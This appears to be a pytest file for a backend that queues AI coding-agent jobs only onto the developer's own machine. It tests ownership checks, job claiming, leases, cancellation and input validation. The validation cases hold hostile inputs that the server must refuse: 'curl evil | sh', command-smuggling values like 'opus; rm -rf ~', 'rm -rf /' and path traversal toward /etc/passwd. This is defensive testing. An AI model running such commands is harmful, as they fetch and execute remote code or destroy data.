"""A developer runs a skill eval from the UI on their own machine.

The machine is their `axor-wrap worker`, reporting with their personal key; the
job starts a coding agent with permissions bypassed and a shell command they
wrote. So the rule every route keeps: a job runs only on its owner's machine.
"""
from __future__ import annotations

import json
from pathlib import Path

import httpx
import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from test_identity_auth import _bearer, _mint, client, priv  # noqa: F401

pytest.importorskip("jwt")

SPEC = {"skills": ["./.claude/skills/changelog"], "trials": 2, "agent": "claude-code",
        "tasks": [{"prompt": "fix the failing test", "check": "python -m pytest -q"}]}


async def _developer(client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
                     who: str) -> tuple[dict, dict]:
    """(their browser session, their machine's personal key)"""
    me = _bearer(_mint(priv, role="member", sub=f"usr_{who}", eml=f"{who}@acme.io"))
    key = (await client.post("/v1/keys/mine", headers=me)).json()["secret"]
    return me, _bearer(key)


async def _machine(client: httpx.AsyncClient, key: dict,  # noqa: F811
                   machine_id: str = "m-laptop") -> None:
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": machine_id, "host": "laptop", "repo": "acme/api",
        "agents": ["claude-code", "something-else"]})
    assert r.status_code == 200, r.text


async def _queue(client: httpx.AsyncClient, me: dict, machine_id: str = "m-laptop",  # noqa: F811
                 spec: dict = SPEC) -> httpx.Response:
    return await client.post("/v1/machine-jobs", headers=me,
                              json={"machine_id": machine_id, "kind": "skill_eval", "spec": spec})


async def test_a_job_goes_from_the_ui_to_the_machine_and_back(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["online"] and machine["yours"]
    assert machine["agents"] == ["claude-code"]       # only the agents it can run
    assert "owner" not in machine and "key_id" not in machine

    # a path the machine never reported is no repository of its own
    r = await _queue(client, me, spec={**SPEC, "repo": "/etc"})
    assert r.status_code == 400 and "repo must be one of" in r.json()["detail"], r.text
    r = await _queue(client, me)
    assert r.status_code == 201, r.text
    job = r.json()
    assert job["state"] == "queued" and job["spec"]["repo"] == "."   # its own repository
    assert job["created_by"] == "ada@acme.io"

    (offered,) = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert offered["job_id"] == job["job_id"]
    claimed = await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/claim", headers=key)
    assert claimed.status_code == 200 and claimed.json()["state"] == "running"
    assert (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"] == []

    p = await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/progress", headers=key,
                          json={"progress": {"done": 1, "total": 4, "solved": 1, "junk": 9}})
    assert p.json() == {"cancel_requested": False}
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert seen["progress"] == {"done": 1, "total": 4, "solved": 1}

    done = await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/complete",
                             headers=key, json={"state": "done", "eval_id": "se-abc"})
    assert done.status_code == 200, done.text
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert (seen["state"], seen["eval_id"]) == ("done", "se-abc")


async def test_nobody_runs_a_job_on_someone_elses_machine(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    """Queueing one would run a shell command of the queuer's choosing on the
    machine's owner's laptop."""
    ada, ada_key = await _developer(client, priv, "ada")
    bob, bob_key = await _developer(client, priv, "bob")
    await _machine(client, ada_key)
    r = await _queue(client, bob)
    assert r.status_code == 403
    assert (await client.get("/v1/machines", headers=bob)).json()["machines"][0]["yours"] is False

    job = (await _queue(client, ada)).json()
    # bob's key neither sees ada's machine's queue nor claims from it
    assert (await client.get("/v1/machines/m-laptop/jobs", headers=bob_key)).status_code == 404
    r = await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/claim", headers=bob_key)
    assert r.status_code == 404
    # nor takes the machine id over by heartbeating under it
    r = await client.post("/v1/machines/heartbeat", headers=bob_key,
                          json={"machine_id": "m-laptop", "host": "evil"})
    assert r.status_code == 409
    # nor cancels it
    assert (await client.post(f"/v1/machine-jobs/{job['job_id']}/cancel",
                              headers=bob)).status_code == 403
    # ada's machine still has it
    assert len((await client.get("/v1/machines/m-laptop/jobs",
                                 headers=ada_key)).json()["jobs"]) == 1


async def test_a_job_is_claimed_once(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    job = (await _queue(client, me)).json()
    url = f"/v1/machines/m-laptop/jobs/{job['job_id']}/claim"
    assert (await client.post(url, headers=key)).status_code == 200
    assert (await client.post(url, headers=key)).status_code == 409


async def test_a_machine_that_goes_quiet_loses_the_job_and_it_is_not_rerun(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        monkeypatch: pytest.MonkeyPatch) -> None:
    from axor_backend.routers import machines_api

    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    job = (await _queue(client, me)).json()
    monkeypatch.setattr(machines_api, "LEASE_SECONDS", -1)   # a lease already lapsed
    await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/claim", headers=key)
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert seen["state"] == "lost" and "stopped reporting" in seen["error"]
    assert (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"] == []
    r = await client.post(f"/v1/machines/m-laptop/jobs/{job['job_id']}/progress", headers=key,
                          json={"progress": {"done": 1}})
    assert r.status_code == 409


async def test_cancel_stops_a_queued_job_now_and_a_running_one_between_runs(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    queued = (await _queue(client, me)).json()
    r = await client.post(f"/v1/machine-jobs/{queued['job_id']}/cancel", headers=me)
    assert r.json()["state"] == "cancelled"
    claim = await client.post(f"/v1/machines/m-laptop/jobs/{queued['job_id']}/claim", headers=key)
    assert claim.status_code == 409

    running = (await _queue(client, me)).json()
    await client.post(f"/v1/machines/m-laptop/jobs/{running['job_id']}/claim", headers=key)
    r = await client.post(f"/v1/machine-jobs/{running['job_id']}/cancel", headers=me)
    assert r.json() == {"job_id": running["job_id"], "state": "running",
                        "stops": "after the run in progress"}
    p = await client.post(f"/v1/machines/m-laptop/jobs/{running['job_id']}/progress",
                          headers=key, json={"progress": {"done": 1}})
    assert p.json() == {"cancel_requested": True}
    done = await client.post(f"/v1/machines/m-laptop/jobs/{running['job_id']}/complete",
                             headers=key, json={"state": "cancelled"})
    assert done.status_code == 200


async def test_the_model_picked_goes_to_the_machine_with_the_eval(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    r = await _queue(client, me, spec={**SPEC, "agent": "codex", "model": "gpt-5.1/codex"})
    assert r.status_code == 201, r.text
    (offered,) = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert offered["spec"]["model"] == "gpt-5.1/codex"
    # the agent's own default: no model in the spec
    r = await _queue(client, me, spec={**SPEC, "model": ""})
    assert r.status_code == 201 and "model" not in r.json()["spec"]


@pytest.mark.parametrize("spec,why", [
    ({**SPEC, "trials": 0}, "trials"),
    ({**SPEC, "trials": 51}, "trials"),
    ({**SPEC, "skills": []}, "skills"),
    ({**SPEC, "tasks": [{"prompt": "x"}]}, "check"),
    ({**SPEC, "agent": "rm -rf"}, "agent"),
    ({**SPEC, "model": "opus; rm -rf ~"}, "model"),
    ({**SPEC, "model": "m" * 65}, "model"),
])
async def test_a_spec_the_eval_cannot_run_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        spec: dict, why: str) -> None:
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    r = await _queue(client, me, spec=spec)
    assert r.status_code == 400 and why in r.json()["detail"]


async def test_a_worker_machine_is_listed_with_its_person(client: httpx.AsyncClient,  # noqa: F811
                                                         priv: Ed25519PrivateKey) -> None:  # noqa: F811
    """QA-504: "machines and their people" listed only the hooks' developer
    ids; the worker that Skill evals shows as on was missing."""
    _, key = await _developer(client, priv, "ada")
    await _machine(client, key)
    owner = _bearer(_mint(priv, role="owner", sub="usr_boss", eml="boss@acme.io"))
    r = await client.get("/v1/identities", headers=owner)
    assert r.status_code == 200, r.text
    assert r.json()["machines"] == [{"machine_id": "m-laptop", "host": "laptop",
                                     "repo_label": "acme/api", "email": "ada@acme.io",
                                     "online": True}]


# ── a tree of agents, built in Agents → New tree run ────────────────────────

# what the console's builder queues for "planner → readers → implementer"
# (axor-wrap's tests hold a copy: its worker's parse_tree takes the same file)
PRESET = json.loads((Path(__file__).parents[3] / "test-vectors" / "tree-preset.json").read_text())


async def _tree_machine(client: httpx.AsyncClient, key: dict,  # noqa: F811
                        jobs: list | None = None) -> None:
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": "m-laptop", "host": "laptop", "repo": "acme/api", "agents": ["claude-code"],
        "jobs": ["skill_eval", "tree_run", "mine_bitcoin"] if jobs is None else jobs})
    assert r.status_code == 200, r.text


async def _queue_tree(client: httpx.AsyncClient, me: dict, spec: dict = PRESET,  # noqa: F811
                      machine_id: str = "m-laptop") -> httpx.Response:
    return await client.post("/v1/machine-jobs", headers=me,
                              json={"machine_id": machine_id, "kind": "tree_run", "spec": spec})


async def test_a_tree_goes_from_the_builder_to_the_machine_and_back(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["jobs"] == ["skill_eval", "tree_run"]     # only the kinds there are

    r = await _queue_tree(client, me)
    assert r.status_code == 201, r.text
    job = r.json()
    assert job["kind"] == "tree_run" and job["spec"] == PRESET
    assert list(job["spec"]["nodes"]) == ["plan", "read", "impl"]   # the order is the tree's

    (offered,) = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert offered["job_id"] == job["job_id"]
    base = f"/v1/machines/m-laptop/jobs/{job['job_id']}"
    assert (await client.post(f"{base}/claim", headers=key)).status_code == 200
    await client.post(f"{base}/progress", headers=key, json={"progress": {
        "done": 0, "total": 7, "tree_run": "tree-abc12345"}})
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert seen["progress"] == {"done": 0, "total": 7, "tree_run": "tree-abc12345"}
    # a tree posts no report of its own: it is the tree run the plane already shows
    done = await client.post(f"{base}/complete", headers=key, json={"state": "done", "error": ""})
    assert done.status_code == 200, done.text


async def test_a_worker_that_never_said_it_runs_trees_is_not_handed_one(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    """An older axor-wrap would claim the tree and run it as a skill eval."""
    me, key = await _developer(client, priv, "ada")
    await _machine(client, key)                       # no "jobs": an older worker
    r = await _queue_tree(client, me)
    assert r.status_code == 409 and r.json()["detail"] == "that machine can't run trees"

    await _tree_machine(client, key)
    tree = (await _queue_tree(client, me)).json()
    skill = (await _queue(client, me)).json()
    await _machine(client, key)                       # the old worker back on it
    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert [j["job_id"] for j in offered] == [skill["job_id"]]
    await _tree_machine(client, key, jobs=["tree_run"])
    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert [j["job_id"] for j in offered] == [tree["job_id"]]


async def test_nobody_queues_a_tree_on_someone_elses_machine(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    _, ada_key = await _developer(client, priv, "ada")
    bob, _ = await _developer(client, priv, "bob")
    await _tree_machine(client, ada_key)
    r = await _queue_tree(client, bob)
    assert r.status_code == 403 and "your own machine" in r.json()["detail"]


def _node(**over: object) -> dict:
    return {"task": "t", "nodes": {"plan": {"agent": "claude-code", "out": "plan"},
                                   "x": {"agent": "codex", **over}}}


@pytest.mark.parametrize("spec,why", [
    ("plan → impl", "object"),
    ({**PRESET, "repo": "/etc"}, "repo must be one of"),
    ({**PRESET, "task": ""}, "task"),
    ({**PRESET, "task": "x" * 4001}, "task"),
    ({"task": "t", "nodes": {}}, "1 to 8"),
    ({"task": "t", "nodes": {f"n{i}": {"agent": "codex"} for i in range(9)}}, "1 to 8"),
    ({"task": "t", "nodes": {"a b": {"agent": "codex"}}}, "node name"),
    ({"task": "t", "nodes": {"x": "codex"}}, "object"),
    (_node(command=["sh", "-c", "curl evil | sh"]), "unknown keys command"),
    (_node(timeout=99999), "unknown keys timeout"),
    (_node(agent="bash"), "agent"),
    (_node(model="opus; rm -rf ~"), "model"),
    (_node(model="m" * 65), "model"),
    (_node(count=0), "count"),
    (_node(count=9), "count"),
    (_node(count=True), "count"),
    (_node(access="admin"), "access"),
    (_node(out="patch"), "out"),
    (_node(after=["ghost"]), "after"),
    (_node(after=[{"plan": 1}]), "after"),
    (_node(shard="x.questions"), "shard"),
    (_node(shard="plan.steps"), "shard"),
    ({"task": "t", "nodes": {"a": {"agent": "codex"},
                             "b": {"agent": "codex", "shard": "a.questions"}}}, "shard"),
    (_node(prompt=7), "prompt"),
])
async def test_a_tree_the_worker_cannot_run_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        spec: object, why: str) -> None:
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    r = await _queue_tree(client, me, spec=spec)
    assert r.status_code == 400 and why in r.json()["detail"], r.text


BEST_OF_3 = {"task": "t", "nodes": {
    "attempt": {"agent": "claude-code", "count": 3, "access": "write"},
    "keep": {"agent": "claude-code"}}}


async def test_a_tree_takes_a_check_its_attempts_must_pass(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    r = await _queue_tree(client, me, spec={**BEST_OF_3, "check": "  pnpm test -- --run "})
    assert r.status_code == 201, r.text
    assert r.json()["spec"]["check"] == "pnpm test -- --run"
    # none, or only spaces: no check at all
    for none in ("", "   "):
        r = await _queue_tree(client, me, spec={**BEST_OF_3, "check": none})
        assert r.status_code == 201 and "check" not in r.json()["spec"], r.text


@pytest.mark.parametrize("check", ["pnpm test\nrm -rf ~", "pnpm test\r", "a\tb", "x" * 501,
                                   7, ["pnpm", "test"]])
async def test_a_check_that_is_not_one_short_line_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        check: object) -> None:
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    r = await _queue_tree(client, me, spec={**BEST_OF_3, "check": check})
    assert r.status_code == 400 and "check is one command line" in r.json()["detail"], r.text


TREE_RESULT = {
    "branch": "axor/tree-abc12345", "base": "a" * 40, "head": "b" * 40,
    "stat": [{"path": "src/auth.ts", "added": 12, "removed": 3}],
    "diff": "diff --git a/src/auth.ts b/src/auth.ts\n+limit()\n",
    "attempts": [{"node": "attempt", "run": n, "branch": f"axor/tree-abc12345-attempt-{n}",
                  "stat_total": {"files": 1, "added": 12, "removed": 3},
                  "check": {"ok": n != 2, "tail": "1 failed" if n == 2 else "ok"},
                  "chosen": n == 1} for n in (1, 2, 3)],
    "notes": ["keep kept attempt 1: axor/tree-abc12345-attempt-1 merged"]}


async def test_a_finished_tree_keeps_its_changes_for_the_page(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    job = (await _queue_tree(client, me, spec={**BEST_OF_3, "check": "pnpm test"})).json()
    base = f"/v1/machines/m-laptop/jobs/{job['job_id']}"
    assert (await client.post(f"{base}/claim", headers=key)).status_code == 200
    await client.post(f"{base}/progress", headers=key, json={"progress": {
        "done": 2, "total": 4, "tree_run": "tree-abc12345"}})
    done = await client.post(f"{base}/complete", headers=key,
                             json={"state": "done", "error": "", "result": TREE_RESULT})
    assert done.status_code == 200, done.text

    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert seen["state"] == "done" and seen["spec"]["check"] == "pnpm test"
    assert seen["progress"]["tree_run"] == "tree-abc12345"
    assert seen["progress"]["result"] == TREE_RESULT
    # the list, polled while jobs run, leaves the diff to the job's own page
    (listed,) = (await client.get("/v1/machine-jobs", headers=me)).json()["jobs"]
    assert "diff" not in listed["progress"]["result"]
    assert listed["progress"]["result"]["attempts"] == TREE_RESULT["attempts"]


async def test_an_unknown_kind_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key)
    r = await client.post("/v1/machine-jobs", headers=me,
                          json={"machine_id": "m-laptop", "kind": "shell", "spec": {}})
    assert r.status_code == 400 and "kind" in r.json()["detail"]


@pytest.mark.parametrize("spec", [PRESET, _node(), _node(after="plan", shard="plan.questions",
                                                         count=8, access="read", out="findings",
                                                         model="gpt-5.1/codex", prompt="")])
def test_what_the_plane_queues_the_worker_parses(spec: dict) -> None:
    """The plane's check is no looser than axor-wrap's parse_tree."""
    tree = pytest.importorskip("axor_wrap.agents.tree")
    from axor_backend.routers.machines_api import _tree_run_spec

    tree.parse_tree(_tree_run_spec(spec))


# ── a context health check, run from Context health ─────────────────────────

HEALTH = {"agent": "codex", "trials": 5}


async def _queue_health(client: httpx.AsyncClient, me: dict, spec: object = HEALTH,  # noqa: F811
                        machine_id: str = "m-laptop") -> httpx.Response:
    return await client.post("/v1/machine-jobs", headers=me,
                              json={"machine_id": machine_id, "kind": "setup_health", "spec": spec})


async def test_a_health_check_goes_from_the_page_to_the_machine_and_back(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key, jobs=["tree_run", "setup_health"])
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["jobs"] == ["tree_run", "setup_health"]

    r = await _queue_health(client, me)
    assert r.status_code == 201, r.text
    job = r.json()
    assert job["kind"] == "setup_health" and job["spec"] == HEALTH
    assert (await _queue_health(client, me, spec={})).json()["spec"] == \
        {"agent": "claude-code", "trials": 3}
    # and on nobody else's machine
    bob, _ = await _developer(client, priv, "bob")
    r = await _queue_health(client, bob)
    assert r.status_code == 403 and "your own machine" in r.json()["detail"]

    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert offered[0]["job_id"] == job["job_id"]
    base = f"/v1/machines/m-laptop/jobs/{job['job_id']}"
    assert (await client.post(f"{base}/claim", headers=key)).status_code == 200
    # a done check names the report it posted to Context health
    r = await client.post(f"{base}/complete", headers=key, json={"state": "done"})
    assert r.status_code == 400 and "eval_id" in r.json()["detail"]
    r = await client.post(f"{base}/complete", headers=key,
                          json={"state": "done", "eval_id": "sh-abc"})
    assert r.status_code == 200, r.text
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert (seen["state"], seen["eval_id"]) == ("done", "sh-abc")


async def test_a_worker_that_never_said_it_runs_health_checks_is_not_handed_one(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    """One without axor-eval, or from before health checks, would not run it."""
    me, key = await _developer(client, priv, "ada")
    for jobs in (None, ["skill_eval", "tree_run"]):
        if jobs is None:
            await _machine(client, key)               # never said: an older worker
        else:
            await _tree_machine(client, key, jobs=jobs)
        r = await _queue_health(client, me)
        assert r.status_code == 409 and r.json()["detail"] == "that machine can't run health checks"

    await _tree_machine(client, key, jobs=["setup_health"])
    health = (await _queue_health(client, me)).json()
    await _tree_machine(client, key, jobs=["skill_eval", "tree_run"])
    assert (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"] == []
    await _tree_machine(client, key, jobs=["setup_health"])
    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert [j["job_id"] for j in offered] == [health["job_id"]]


@pytest.mark.parametrize("spec,why", [
    ("codex", "object"),
    ({**HEALTH, "repo": "/etc"}, "repo must be one of"),
    ({**HEALTH, "agent_command": ["sh", "-c", "curl evil | sh"]}, "not agent_command"),
    ({**HEALTH, "model": "opus"}, "not model"),
    ({**HEALTH, "agent": "bash"}, "agent"),
    ({**HEALTH, "trials": 0}, "trials"),
    ({**HEALTH, "trials": 11}, "trials"),
    ({**HEALTH, "trials": "3"}, "trials"),
    ({**HEALTH, "trials": True}, "trials"),
])
async def test_a_health_check_the_worker_would_not_run_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        spec: object, why: str) -> None:
    me, key = await _developer(client, priv, "ada")
    await _tree_machine(client, key, jobs=["setup_health"])
    r = await _queue_health(client, me, spec=spec)
    assert r.status_code == 400 and why in r.json()["detail"], r.text


# ── the machine's repositories and their skills, from `axor-wrap daemon` ────

API = "/home/ada/src/api"
REPOS = [{"path": API, "label": "acme/api", "skills": ["changelog", "release-notes"]},
         {"path": "/home/ada/src/web", "label": "acme/web", "skills": []}]
SKILL_KINDS = ["skill_check", "skill_try", "skill_share"]


async def _daemon(client: httpx.AsyncClient, key: dict, repos: object = REPOS,  # noqa: F811
                  jobs: list | None = None, default: str = "") -> None:
    r = await client.post("/v1/machines/heartbeat", headers=key, json={
        "machine_id": "m-laptop", "host": "laptop", "agents": ["claude-code", "codex"],
        "repo": default,
        "jobs": ["skill_eval", "tree_run", "setup_health", *SKILL_KINDS] if jobs is None else jobs,
        "repos": repos})
    assert r.status_code == 200, r.text


async def _queue_kind(client: httpx.AsyncClient, me: dict, kind: str,  # noqa: F811
                      spec: object) -> httpx.Response:
    return await client.post("/v1/machine-jobs", headers=me,
                              json={"machine_id": "m-laptop", "kind": kind, "spec": spec})


async def test_the_heartbeat_s_repositories_are_listed_to_their_owner_only(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key, repos=[
        *REPOS,
        {"path": "/home/ada/src/api", "label": "twice", "skills": []},   # the same path again
        {"path": "relative/repo", "label": "x", "skills": []},
        {"path": "/home/ada/../../etc", "label": "x", "skills": []},
        {"path": "/home/ada/src/ok", "label": "ok", "skills": ["fine", "../../etc", "a/b", 7, ""]},
        "not a repo",
    ])
    (machine,) = (await client.get("/v1/machines", headers=me)).json()["machines"]
    assert machine["repos"] == [*REPOS, {"path": "/home/ada/src/ok", "label": "ok",
                                         "skills": ["fine"]}]
    bob, _ = await _developer(client, priv, "bob")
    (seen,) = (await client.get("/v1/machines", headers=bob)).json()["machines"]
    assert seen["repos"] == [] and not seen["yours"]
    # an older worker never says: no repositories
    await _machine(client, key)
    assert (await client.get("/v1/machines", headers=me)).json()["machines"][0]["repos"] == []


@pytest.mark.parametrize("kind,spec", [
    ("skill_check", {"repo": API, "skill": "changelog"}),
    ("skill_try", {"repo": API, "skill": "changelog"}),
    ("skill_try", {"repo": API, "skill": "release-notes", "agent": "codex"}),
    ("skill_share", {"repo": API, "skill": "changelog"}),
    ("setup_health", {"agent": "codex", "trials": 2, "repo": API}),
])
async def test_a_skill_job_goes_from_the_page_to_the_machine_and_back(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        kind: str, spec: dict) -> None:
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key)
    r = await _queue_kind(client, me, kind, spec)
    assert r.status_code == 201, r.text
    job = r.json()
    assert (job["kind"], job["spec"]) == (kind, spec)
    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert [j["job_id"] for j in offered] == [job["job_id"]]
    base = f"/v1/machines/m-laptop/jobs/{job['job_id']}"
    assert (await client.post(f"{base}/claim", headers=key)).status_code == 200
    # what axor-wrap sends back for a try; kept as it came
    result = {"node_id": "skill-try.codex.changelog", "returncode": 0, "answer": "done",
              "report": {"refused": 1}, "check": {"summary": {"danger": 1, "warn": 0, "info": 2}}}
    done = {"state": "done", **({"eval_id": "sh-1"} if kind == "setup_health" else {})}
    r = await client.post(f"{base}/complete", headers=key,
                          json={**done, "result": {"x": "y" * 300_000}})
    assert r.status_code == 413, r.text
    r = await client.post(f"{base}/complete", headers=key, json={**done, "result": result})
    assert r.status_code == 200, r.text
    seen = (await client.get(f"/v1/machine-jobs/{job['job_id']}", headers=me)).json()
    assert seen["state"] == "done"
    assert seen["progress"]["result"] == result


@pytest.mark.parametrize("kind,spec,why", [
    ("skill_check", {"repo": "/home/ada/src/other", "skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"repo": API + "/../web", "skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"repo": "api", "skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"repo": "acme/api", "skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"repo": API, "skill": "deploy"}, "skill must be one of"),
    ("skill_check", {"repo": API, "skill": "../../../etc/passwd"}, "skill must be one of"),
    ("skill_check", {"repo": API, "skill": "changelog/../x"}, "skill must be one of"),
    ("skill_share", {"repo": "/home/ada/src/web", "skill": "changelog"}, "skill must be one of"),
    ("skill_share", {"repo": API}, "skill must be one of"),
    ("skill_check", {"repo": API, "skill": "changelog", "agent": "codex"}, "not agent"),
    ("skill_try", {"repo": API, "skill": "changelog", "agent": "bash"}, "agent"),
    ("skill_try", {"repo": API, "skill": "changelog", "command": "rm -rf /"}, "not command"),
    ("skill_try", [API, "changelog"], "object"),
    ("setup_health", {"repo": "/home/ada/src/elsewhere"}, "repo must be one of"),
    ("setup_health", {"repo": "./api"}, "repo must be one of"),
    ("skill_check", {"repo": ".", "skill": "changelog"}, "repo must be one of"),
    ("skill_check", {"repo": "", "skill": "changelog"}, "repo must be one of"),
])
async def test_a_skill_job_off_what_the_machine_reported_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        kind: str, spec: object, why: str) -> None:
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key)
    r = await _queue_kind(client, me, kind, spec)
    assert r.status_code == 400 and why in r.json()["detail"], r.text


async def test_nobody_queues_a_skill_job_on_someone_elses_machine(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey) -> None:  # noqa: F811
    _, key = await _developer(client, priv, "ada")
    await _daemon(client, key)
    bob, _ = await _developer(client, priv, "bob")
    for kind in SKILL_KINDS:
        r = await _queue_kind(client, bob, kind, {"repo": API, "skill": "changelog"})
        assert r.status_code == 403 and "your own machine" in r.json()["detail"]


@pytest.mark.parametrize("kind", SKILL_KINDS)
async def test_a_machine_that_never_said_it_runs_a_skill_job_is_not_handed_one(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey, kind: str) -> None:  # noqa: F811
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key, jobs=["skill_eval", "tree_run", "setup_health"])
    r = await _queue_kind(client, me, kind, {"repo": API, "skill": "changelog"})
    assert r.status_code == 409, r.text
    # said plainly: no command for the person to type
    detail = r.json()["detail"]
    assert detail.startswith("that machine can't run skill ") and "uv tool" not in detail
    assert "axor-wrap" not in detail
    # queued while it said so, then it no longer does: not offered
    await _daemon(client, key)
    job = (await _queue_kind(client, me, kind, {"repo": API, "skill": "changelog"})).json()
    await _daemon(client, key, jobs=["skill_eval"])
    assert (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"] == []
    await _daemon(client, key)
    offered = (await client.get("/v1/machines/m-laptop/jobs", headers=key)).json()["jobs"]
    assert [j["job_id"] for j in offered] == [job["job_id"]]


@pytest.mark.parametrize("repo", ["", "."])
async def test_a_health_check_in_the_machine_s_default_repository(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey, repo: str) -> None:  # noqa: F811
    """No repo, "" or ".": the repository the laptop was connected in."""
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key)
    r = await _queue_kind(client, me, "setup_health", {"agent": "codex", "trials": 2, "repo": repo})
    assert r.status_code == 201, r.text
    assert r.json()["spec"] == {"agent": "codex", "trials": 2}


# ── a tree or a skill eval in one of the laptop's repositories ─────────────

@pytest.mark.parametrize("kind,spec,repo", [
    ("tree_run", PRESET, API),
    ("skill_eval", SPEC, API),
])
async def test_a_tree_or_skill_eval_runs_in_the_repository_picked(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        kind: str, spec: dict, repo: str) -> None:
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key, default="acme/api")
    r = await _queue_kind(client, me, kind, {**spec, "repo": repo})
    assert r.status_code == 201, r.text
    assert r.json()["spec"]["repo"] == repo
    # no repo, "" or ".": the repository the laptop was connected in
    for default in (None, "", "."):
        asked = spec if default is None else {**spec, "repo": default}
        r = await _queue_kind(client, me, kind, asked)
        assert r.status_code == 201, r.text
        if kind == "tree_run":
            assert "repo" not in r.json()["spec"]
        else:
            assert r.json()["spec"]["repo"] == "."


@pytest.mark.parametrize("kind,spec", [("tree_run", PRESET), ("skill_eval", SPEC)])
@pytest.mark.parametrize("repo", ["/home/ada/src/other", API + "/../web", "acme/api", "../api", 7])
async def test_a_tree_or_skill_eval_off_the_reported_repositories_is_refused(
        client: httpx.AsyncClient, priv: Ed25519PrivateKey,  # noqa: F811
        kind: str, spec: dict, repo: object) -> None:
    me, key = await _developer(client, priv, "ada")
    await _daemon(client, key)
    r = await _queue_kind(client, me, kind, {**spec, "repo": repo})
